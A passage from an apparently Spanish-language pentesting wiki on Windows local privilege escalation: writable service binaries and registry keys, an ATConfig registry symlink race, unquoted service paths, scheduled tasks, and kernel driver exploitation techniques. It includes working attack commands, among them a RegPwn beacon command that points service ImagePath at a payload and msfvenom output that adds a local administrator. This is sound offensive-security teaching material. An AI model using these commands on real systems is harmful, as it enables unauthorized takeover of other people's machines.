3. Reemplaza el binario del servicio por una carga útil o por un binario de servicio malicioso válido.
4. Reinicia el servicio con `sc stop <service_name> && sc start <service_name>` (o espera a que se reinicie el equipo o se active el servicio).

Comprobaciones automatizadas útiles:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Si el servicio no permite que un usuario normal lo reinicie, comprueba si se inicia automáticamente al arrancar el equipo, si tiene una acción ante fallos que lo vuelve a iniciar o si la aplicación que lo utiliza puede activarlo indirectamente.

Un EXE de servicio con permisos de escritura aún puede estar bloqueado por el proceso en ejecución. Si un **servicio de .NET Framework** tiene un `<service>.exe.config` adyacente con permisos de escritura, una configuración mal formada puede hacer que CLR falle en el siguiente reinicio y libere el EXE antes de que se ejecute `Main()`. Cuando el proceso termina, se puede reemplazar el binario; la ejecución sigue dependiendo de un inicio posterior del servicio. Esta es una alternativa al [secuestro de configuración de AppDomainManager](dll-hijacking/index.html), que usa el archivo de configuración con permisos de escritura sin reemplazar el EXE. El reemplazo del binario también requiere acceso de escritura al EXE, y un reemplazo administrado necesita una configuración válida para iniciarse.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Permisos de modificación del registro de servicios

Debes comprobar si puedes modificar alguna clave del registro de servicios.\
Puedes **comprobar** tus **permisos** sobre una **clave del registro** del servicio haciendo lo siguiente:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

La prueba de permisos original se formuló así:

Se debe comprobar si **Authenticated Users** o **NT AUTHORITY\INTERACTIVE** tienen permisos `FullControl`. De ser así, se puede modificar el binario que ejecuta el servicio.

Comprueba si **Usuarios autenticados** o **NT AUTHORITY\INTERACTIVE** tienen permisos de escritura en el Registro para una clave de servicio concreta. Una entrada de ACL por sí sola no demuestra que el acceso sea efectivo: importan las entradas de denegación, el token actual y los permisos heredados. Los derechos sobre la clave del Registro son independientes de los derechos `SERVICE_CHANGE_CONFIG` y `SERVICE_START` del objeto de servicio. La escalada también requiere un campo de configuración del servicio que se pueda usar, una forma de activar el servicio y una identidad de servicio con más privilegios. Consulta la [referencia de derechos sobre claves del Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) y la [referencia de derechos de acceso a servicios](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) de Microsoft.

Para cambiar la ruta del binario ejecutado:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Carrera con un vínculo simbólico del Registro para escribir un valor arbitrario en HKLM (ATConfig)

Algunas funciones de accesibilidad de Windows crean claves **ATConfig** por usuario que, posteriormente, un proceso de **SYSTEM** copia en una clave de sesión de HKLM. Una **carrera con un vínculo simbólico** del Registro puede redirigir esa escritura privilegiada a **cualquier ruta de HKLM**, lo que proporciona una primitiva de **escritura de valores** arbitrarios en HKLM.<sup>[[18]](#references)</sup>

Ubicaciones de las claves (ejemplo: Teclado en pantalla `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` enumera las funciones de accesibilidad instaladas.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` almacena la configuración controlada por el usuario.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` se crea durante el inicio de sesión o las transiciones al escritorio seguro y el usuario puede escribir en ella.

Flujo de explotación (CVE-2026-24291 / ATConfig):

1. Rellena el valor de **ATConfig de HKCU** que quieres que escriba SYSTEM.
2. Activa la copia al escritorio seguro (por ejemplo, **LockWorkstation**), que inicia el flujo del agente de accesibilidad.
3. **Gana la carrera** colocando un **oplock** en `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; cuando se active el oplock, sustituye la clave **ATConfig de sesión de HKLM** por un **vínculo del Registro** a un destino protegido de HKLM.
4. SYSTEM escribe el valor elegido por el atacante en la ruta de HKLM redirigida.

Una vez que puedas escribir valores arbitrarios en HKLM, aprovecha la situación para obtener una elevación local de privilegios (LPE) sobrescribiendo valores de configuración del servicio:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/línea de comandos)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Elige un servicio que un usuario normal pueda iniciar (por ejemplo, **`msiserver`**) y actívalo después de la escritura. **Nota:** la implementación pública del exploit **bloquea la estación de trabajo** como parte de la carrera.

Herramientas de ejemplo (RegPwn BOF / independiente):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Permisos AppendData/AddSubdirectory en el Registro de servicios

Si tienes este permiso sobre un registro, significa que **puedes crear subregistros a partir de este**. En el caso de los servicios de Windows, esto es **suficiente para ejecutar código arbitrario:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Rutas de servicio sin comillas

Si la ruta a un ejecutable no está entre comillas, Windows intentará ejecutar cada ruta terminada antes de un espacio.

Por ejemplo, para la ruta `C:\Program Files\Some Folder\Service.exe`, Windows intentará ejecutar:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Muestra todas las rutas de servicio sin comillas, excluyendo las correspondientes a servicios integrados de Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Puedes detectar y aprovechar** esta vulnerabilidad con Metasploit: `exploit/windows/local/trusted\_service\_path` Puedes crear manualmente un binario de servicio con Metasploit:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Acciones de recuperación

Windows permite a los usuarios especificar las acciones que se llevarán a cabo si un servicio falla. Esta función se puede configurar para apuntar a un binario. Si este binario se puede reemplazar, podría ser posible escalar privilegios. Encontrarás más detalles en la [documentación oficial](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Destinos de scripts de tareas programadas

Para una tarea habilitada que ejecute `cmd.exe /c` con un archivo `.bat` o `.cmd`, comprueba tanto el script indicado en los **argumentos de la acción** como `cmd.exe`. Lo mismo se aplica al argumento de archivo explícito de un intérprete, como `-File` de PowerShell. Si un archivo por lotes programado contiene una llamada literal a `-File` de PowerShell, inspecciona también la ACL del script al que hace referencia; las variables, las condicionales y el encadenamiento de comandos requieren un análisis manual. Un script o directorio principal en el que quien llama pueda escribir solo permite ejecutar código entre cuentas si la entidad de seguridad configurada para la tarea es distinta de quien llama y la tarea realmente llega a esa acción. Una ACL que solo permita anexar contenido puede ser relevante para los scripts, pero un `exit` anterior u otro flujo de control puede impedir que se ejecuten las líneas añadidas. Confirma las ACL efectivas, el [contexto de ejecución de la tarea](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), el directorio de trabajo, el desencadenador y la directiva de control de aplicaciones antes de afirmar que hay una escalada. La inspección del inventario no debe modificar el script ni iniciar la tarea.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Flujos con nombre en archivos accesibles

En NTFS, un archivo legible puede tener un flujo `:$DATA` con nombre cuyo contenido no aparece en un listado de directorio normal. Para un conjunto pequeño y pertinente de copias de seguridad o archivos de configuración accesibles, revisa los **nombres y tamaños** de los flujos antes de abrir su contenido; Windows permite acceder a ellos mediante [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), y PowerShell mediante [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Un nombre de flujo que sugiera un secreto es solo una pista. Comprueba los permisos efectivos de lectura del archivo, la compatibilidad del sistema de archivos con flujos, si el flujo contiene credenciales utilizables y con qué cuenta se autentican realmente. Evita los análisis recursivos de flujos y mostrar su contenido durante la enumeración rutinaria.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Entradas auxiliares programadas del Windows Driver Kit

El Windows Driver Kit opcional incluye `StandaloneRunner.exe`, que puede consumir `command.txt`, `reboot.rsf` y un archivo de proyecto `working\rsf.rsf` desde su directorio de ejecución. Una tarea programada o un servicio que inicia este auxiliar con una cuenta con privilegios puede convertir el acceso de escritura de bajo privilegio a esas entradas en ejecución de comandos con el contexto de esa cuenta, aunque el propio ejecutable auxiliar esté protegido. Confirme cuál es el consumidor con privilegios y que se puedan crear o modificar **ambos** archivos auxiliares; encontrar únicamente el auxiliar no es suficiente.

En una tarea programada, inspeccione [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) en su acción y las ACL de las dos rutas de los archivos auxiliares. Si la tarea no especifica un directorio de trabajo, el directorio del ejecutable es solo una pista que se debe verificar, no una prueba de dónde lee la tarea sus entradas. También debe cumplirse el requisito del archivo de trabajo del proyecto. Compruebe la cuenta principal real de la tarea en lugar de dar por sentado que se ejecuta como SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Aplicaciones

### <span class="translation-source-anchor" id="installed-applications"></span>Aplicaciones instaladas

Compruebe los **permisos de los binarios** (quizá pueda sobrescribir uno y escalar privilegios) y de las **carpetas** ([secuestro de DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Ruta de reparación del agente de Checkmk para Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) afecta a versiones antiguas del agente de Checkmk para Windows que escribían archivos de comandos en `C:\Windows\Temp` y luego ejecutaban un archivo preexistente protegido contra escritura si fallaba el reemplazo. El proveedor corrigió el problema en 2.1.0p40, 2.2.0p23, 2.3.0b1 y 2.4.0b1. Compruebe el nivel completo de parches instalado y si puede ejecutarse la operación afectada del agente; una etiqueta que solo indique la rama, como `2.1`, no permite determinar la exposición. La enumeración puede inspeccionar la versión, el estado del servicio y los permisos de Temp sin crear archivos ni activar comandos del agente.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Revisión del servicio SAML de ADSelfService Plus

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) afectaba a la compilación 6210 y anteriores de ADSelfService Plus; el proveedor lo corrigió en la compilación 6211. Solo es pertinente si SAML SSO **está o estuvo** habilitado. Por tanto, una entrada de producto instalado o una ruta de servicio es una pista, no un veredicto de vulnerabilidad: confirme la compilación exacta, el historial de configuración de SAML, la accesibilidad del servicio desde la red y la cuenta con la que se ejecuta. La ejecución de código a través del servicio hereda los privilegios de esa cuenta; para que se ejecute como SYSTEM, la instancia debe ejecutarse como SYSTEM. Un archivo `OfflineBackup_*.ezip` legible en el directorio Backup del producto es una pista independiente sobre una copia de seguridad cifrada, no una prueba de que haya credenciales utilizables ni de que exista esta vulnerabilidad de SAML. Registre su ruta y sus derechos de acceso sin descomprimirlo durante la enumeración rutinaria.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Límites entre el controlador de Jenkins y las cuentas de dominio

En un controlador Jenkins de Windows, distinga entre el permiso para crear o configurar un trabajo y el permiso para iniciarlo: [Jenkins documenta estos derechos por separado como `Job/Create`, `Job/Configure` y `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Una tarea programada configurada o un desencadenador remoto pueden ofrecer otra vía para compilar, pero confirma que esté habilitada y que la compilación se ejecute realmente. La ejecución se realiza con la identidad del controlador o del agente seleccionado, y una credencial almacenada solo se puede usar si el trabajo tiene acceso a su ámbito. Por separado, inspecciona el acceso a los metadatos de `JENKINS_HOME`: Jenkins guarda material de credenciales y claves de cifrado en `credentials.xml`, `secrets/hudson.util.Secret` y `secrets/master.key` ([almacenamiento de secretos de Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Su mera presencia no revela una contraseña; verifica el **acceso de lectura a los archivos necesarios** y una vía independiente para reutilizar la cuenta, sin imprimir secretos en resultados compartidos. Si esa cuenta tiene permiso de escritura en `scriptPath` del objeto de usuario de AD, confirma que la ruta del script permita escritura y que exista un inicio de sesión real o un proceso programado que se ejecute como el usuario objetivo antes de considerarlo una ejecución entre usuarios. Para confirmar un control adicional de grupos, verifica por separado los derechos efectivos de AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identidad del agente autohospedado de Azure Pipelines

En un proyecto de Azure DevOps Server o Azure Pipelines, distingue el permiso para **crear o editar** una canalización del permiso para **ponerla en cola** y usar el grupo de agentes seleccionado; [Microsoft documenta por separado los permisos de las canalizaciones](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) y la [autorización de grupos](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Si una cuenta con menos privilegios puede enviar un paso de script y ejecutar esa canalización en un agente Windows autohospedado, el paso se ejecuta como la [cuenta del sistema operativo configurada para el agente](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Verifica la canalización exacta, las restricciones de rama y recursos, el grupo autorizado, el trabajo ejecutable y la identidad del servicio del agente antes de afirmar que se produce una transición entre usuarios o a SYSTEM. Un agente instalado, un rol de proyecto o el permiso de escritura en un repositorio son solo indicios; durante la enumeración pasiva, revisa los permisos y los metadatos locales del servicio sin iniciar una compilación.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Credenciales de Microsoft Entra Connect Sync

[Microsoft distingue](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) la **cuenta de servicio ADSync**, que ejecuta el servicio de sincronización y accede a su base de datos SQL, de la **cuenta del conector de AD DS**, cuyos permisos de directorio dependen de las funciones de sincronización configuradas. Las credenciales del conector se almacenan cifradas en esa base de datos, y el material de las claves está [protegido por DPAPI bajo la cuenta de servicio ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). La mera instalación de un servicio de sincronización, la existencia de un grupo cuyo nombre parece indicar administración local o la visibilidad de la base de datos no demuestran que haya credenciales que se puedan descifrar ni que sea posible elevar privilegios en el dominio. Revisa por separado los derechos reales de lectura de la base de datos, el acceso a la cuenta de servicio y a las claves, la instalación y la disposición de SQL, la identidad configurada para el conector y los privilegios efectivos de AD de esa identidad. La enumeración rutinaria debe mostrar únicamente metadatos del servicio y de acceso, no consultar ni imprimir los secretos almacenados.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Permisos de las DLL de compatibilidad con controladores de impresora

Un controlador de impresora instalado puede tener DLL de compatibilidad en `C:\ProgramData` y cargarlas en un proceso de impresión con más privilegios. Revisa las ACL del directorio exacto del controlador y de sus DLL, incluidos los directorios superiores y los puntos de análisis, aunque se deniegue la enumeración de WMI de impresoras. Para el [problema del controlador de impresora Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), la ruta indicada era `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [la divulgación original](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) describe la carga de DLL por parte de `PrintIsolationHost.exe`. Una ACL con permisos de escritura es solo una pista: verifica el acceso efectivo de escritura después de las entradas de denegación, que el controlador correspondiente esté instalado y cargue el archivo con una identidad privilegiada, y si el controlador actualizado del proveedor o su programa de seguridad han corregido la instalación. No deduzcas que existe una vulnerabilidad basándote únicamente en el nombre del directorio o la versión del controlador.

### <span class="translation-source-anchor" id="write-permissions"></span>Permisos de escritura

Comprueba si puedes modificar algún archivo de configuración para leer algún archivo especial, o si puedes modificar algún binario que vaya a ejecutarse con una cuenta de administrador (tareas programadas).

Una forma de encontrar permisos débiles en carpetas o archivos del sistema es hacer lo siguiente:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Persistencia/ejecución mediante la carga automática de complementos de Notepad++

Notepad++ carga automáticamente cualquier DLL de complemento que esté en sus subcarpetas `plugins`. Si hay una instalación portátil o una copia con permisos de escritura, colocar un complemento malicioso permite ejecutar código automáticamente dentro de `notepad++.exe` en cada inicio (incluso desde `DllMain` y las devoluciones de llamada del complemento).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Ejecución al inicio

**Comprueba si puedes sobrescribir alguna entrada del registro o algún binario que vaya a ejecutar otro usuario.**\
**Lee** **la página siguiente** para obtener más información sobre **ubicaciones de ejecución automática interesantes para escalar privilegios**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Controladores

Para conocer las primitivas de corrupción de memoria en controladores y los usos posteriores de primitivas, empieza por el [índice de investigación del kernel de Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). A continuación se enlazan los problemas de condiciones de carrera en operaciones de archivos y de comprobación de acceso.

Busca controladores **de terceros extraños o vulnerables** posibles

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Si un controlador expone una primitiva arbitraria de lectura/escritura del kernel (algo común en controladores IOCTL mal diseñados), puedes escalar privilegios robando directamente un token de SYSTEM de la memoria del kernel.<sup>[[13]](#references)</sup> Consulta aquí la técnica paso a paso:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Material relacionado con la explotación del kernel de Windows:

Para un caso de búfer circular en modo kernel con registros de lectura/escritura modificables por el usuario, consulta la [variante de transmisión en bucle MIDI por USB](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

En los errores de condición de carrera en los que la llamada vulnerable abre una ruta del Administrador de objetos controlada por un atacante, ralentizar deliberadamente la búsqueda (usando componentes de longitud máxima o cadenas profundas de directorios) puede ampliar la ventana de microsegundos a decenas de microsegundos:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF de colas seguras frente a cancelaciones, filtraciones de memoria paginada y pivotes de anillos de E/S

Algunas cadenas de LPE del kernel de Windows pueden construirse a partir de dos errores débiles por separado: una **condición de carrera en el ciclo de vida de una cola segura frente a cancelaciones** que libera una solicitud/CBD mientras el bloqueo de la cola sigue retenido, y una filtración por **liberación del bloqueo antes de la copia** que revela una asignación liberada de memoria paginada durante `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Notas de auditoría y explotación:

- **Liberación con el bloqueo retenido y cancelación posterior**: busca una ruta de éxito que haga **Acquire -> CompleteRequest/free -> Release** mientras la ruta de cancelación hace **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Si la ruta de éxito alcanza `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` antes de liberar el bloqueo de CBDQ/CSQ, un subproceso bloqueado en `NtCancelIoFileEx -> IopCsqCancelRoutine` puede reanudarse más tarde y pasar un `PFLT_CALLBACK_DATA` liberado de vuelta a la rutina de eliminación del controlador.
- **Reclama el objeto de cola liberado** con una asignación de memoria paginada del mismo tamaño y controlada por el atacante. Las entradas de cola de datos de `NPFS` son útiles porque la carga y el tamaño se pueden controlar y luego se pueden examinar mediante operaciones de lectura o consulta anticipada del canalización. Si el objeto liberado contiene enlaces de lista, sobrescríbelos con una **lista cíclica de nodos de solicitud falsos en memoria de usuario** para que el controlador procese repetidamente estructuras de solicitud definidas por el atacante en lugar de terminar en el encabezado de la lista original.
- **Convierte una escritura predecible en una más potente**: si la solicitud falsa redirige un puntero de contexto anidado utilizado por las escrituras de contabilidad (marcas de tiempo/QPC/campos adyacentes al contador de referencias), podrías obtener una escritura del kernel **con dirección controlada, pero no con valor controlado** . En ese caso, apunta al campo **length/size** de un objeto del pool rociado en lugar de a un puntero final de código/datos; después, enumera el rociado hasta que el objeto corrupto produzca una **lectura fuera de límites del pool paginado**.
- **Patrón de divulgación explotable mediante una condición de carrera**: cualquier llamada al sistema que haga `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` es una candidata sólida. La fiabilidad mejora cuando el atacante puede ampliar el búfer copiado (por ejemplo, añadiendo muchas entradas de lista o recursos que aumenten el tamaño final de asignación de un serializador), porque una copia más larga amplía la ventana de reemplazo sin que necesariamente se bloquee el equipo.
- **Objetivos de recarga con abundantes punteros**: las matrices de búferes registrados de **I/O ring** de Windows son excelentes objetivos de divulgación porque el tamaño del pool paginado está bajo el control del atacante (`8 * regBufferCnt`) y cada elemento es un puntero del kernel a un `_IOP_MC_BUFFER_ENTRY`. Filtra una de estas matrices, recupera el `IORING_OBJECT` circundante y luego corrompe **`RegBuffers`** y **`RegBuffersCount`** para que las operaciones posteriores del I/O ring consuman entradas falsificadas por el atacante y permitan lecturas/escrituras arbitrarias en el kernel. Si la única escritura disponible te proporciona un byte estable (por ejemplo, de `KUSER_SHARED_DATA+0x14`), usa **escrituras desalineadas superpuestas** para construir un puntero de usuario con bytes repetidos, como `0x0101010101010101`, y asígnale memoria con `VirtualAlloc`, y coloca allí la matriz falsificada de búferes registrados.<sup>[[30]](#references)</sup>

Indicadores útiles para la depuración:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Una vez que obtengas lectura/escritura arbitraria en el kernel mediante el I/O ring corrupto, roba un token SYSTEM siguiendo el flujo de trabajo habitual posterior a la primitiva:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitivas de corrupción de memoria de las colmenas del Registro

Las vulnerabilidades modernas de las colmenas permiten preparar diseños de memoria deterministas, abusar de descendientes escribibles de HKLM/HKU y convertir la corrupción de metadatos en desbordamientos del pool paginado del kernel sin un controlador personalizado. Aprende aquí la cadena completa:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Confusión de tipos en modo directo de `RtlQueryRegistryValues` a partir de rutas controladas por el atacante

Algunos controladores aceptan una ruta del Registro desde el espacio de usuario, solo validan que sea una cadena UTF-16 válida y luego llaman a `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` con `RTL_QUERY_REGISTRY_DIRECT` hacia un escalar de la pila, como `int readValue`. Si falta `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` se interpreta según el tipo **real** del Registro, no según el tipo que esperaba el desarrollador.

Esto crea dos primitivas útiles:<sup>[[24]](#references)[[25]](#references)</sup>

- **Delegado confundido / oráculo**: una ruta absoluta `\Registry\...` controlada por el usuario permite al controlador consultar claves elegidas por el atacante, revelar su existencia mediante códigos de retorno o registros y, a veces, leer valores a los que el llamador no podría acceder directamente.
- **Corrupción de memoria del kernel**: un destino escalar como `&readValue` se interpreta erróneamente como un `REG_QWORD`, un `UNICODE_STRING` o un búfer binario de tamaño variable, según el tipo del valor del Registro.

Notas prácticas para la explotación:

- **Mitigación de Windows 8 en adelante**: si la consulta alcanza una **colmena no confiable** con `RTL_QUERY_REGISTRY_DIRECT` pero sin `RTL_QUERY_REGISTRY_TYPECHECK`, los llamadores del kernel provocan un bloqueo con `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Para conservar la explotabilidad, busca **claves modificables por el atacante dentro de colmenas de sistema confiables** en lugar de preparar valores en `HKCU`.
- **Preparación en colmenas confiables**: usa NtObjectManager para enumerar descendientes modificables de `\Registry\Machine` y vuelve a ejecutar el análisis con un token **de baja integridad** duplicado para encontrar claves accesibles desde contextos aislados:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: una escritura directa de 8 bytes en un `int` de 4 bytes corrompe datos adyacentes de la pila y puede sobrescribir parcialmente un puntero de función o de devolución de llamada cercano.
- **`REG_SZ` / `REG_EXPAND_SZ`**: el modo directo espera que `EntryContext` apunte a un `UNICODE_STRING`. Si el código primero carga un `REG_DWORD` controlado por el atacante en un escalar de la pila y luego reutiliza ese mismo búfer para leer una cadena, el atacante controla `Length`/`MaximumLength` e influye parcialmente en el puntero `Buffer`, lo que produce una escritura del kernel parcialmente controlada.
- **`REG_BINARY`**: para datos binarios grandes, el modo directo trata el primer `LONG` de `EntryContext` como un tamaño de búfer con signo. Si una lectura previa de `REG_DWORD` deja un valor **negativo** controlado por el atacante en el escalar reutilizado, la siguiente consulta de `REG_BINARY` copia bytes del atacante directamente sobre posiciones adyacentes de la pila, lo que suele ser la vía más sencilla para sobrescribir por completo un puntero de devolución de llamada.

Patrón de búsqueda eficaz: **lecturas heterogéneas del registro en la misma variable de la pila sin reinicializarla**. Busca `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, punteros `EntryContext` reutilizados y rutas de código en las que la primera lectura del registro determina si se realiza una segunda lectura.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Abuso de la ausencia de FILE_DEVICE_SECURE_OPEN en objetos de dispositivo (LPE + eliminación de EDR)

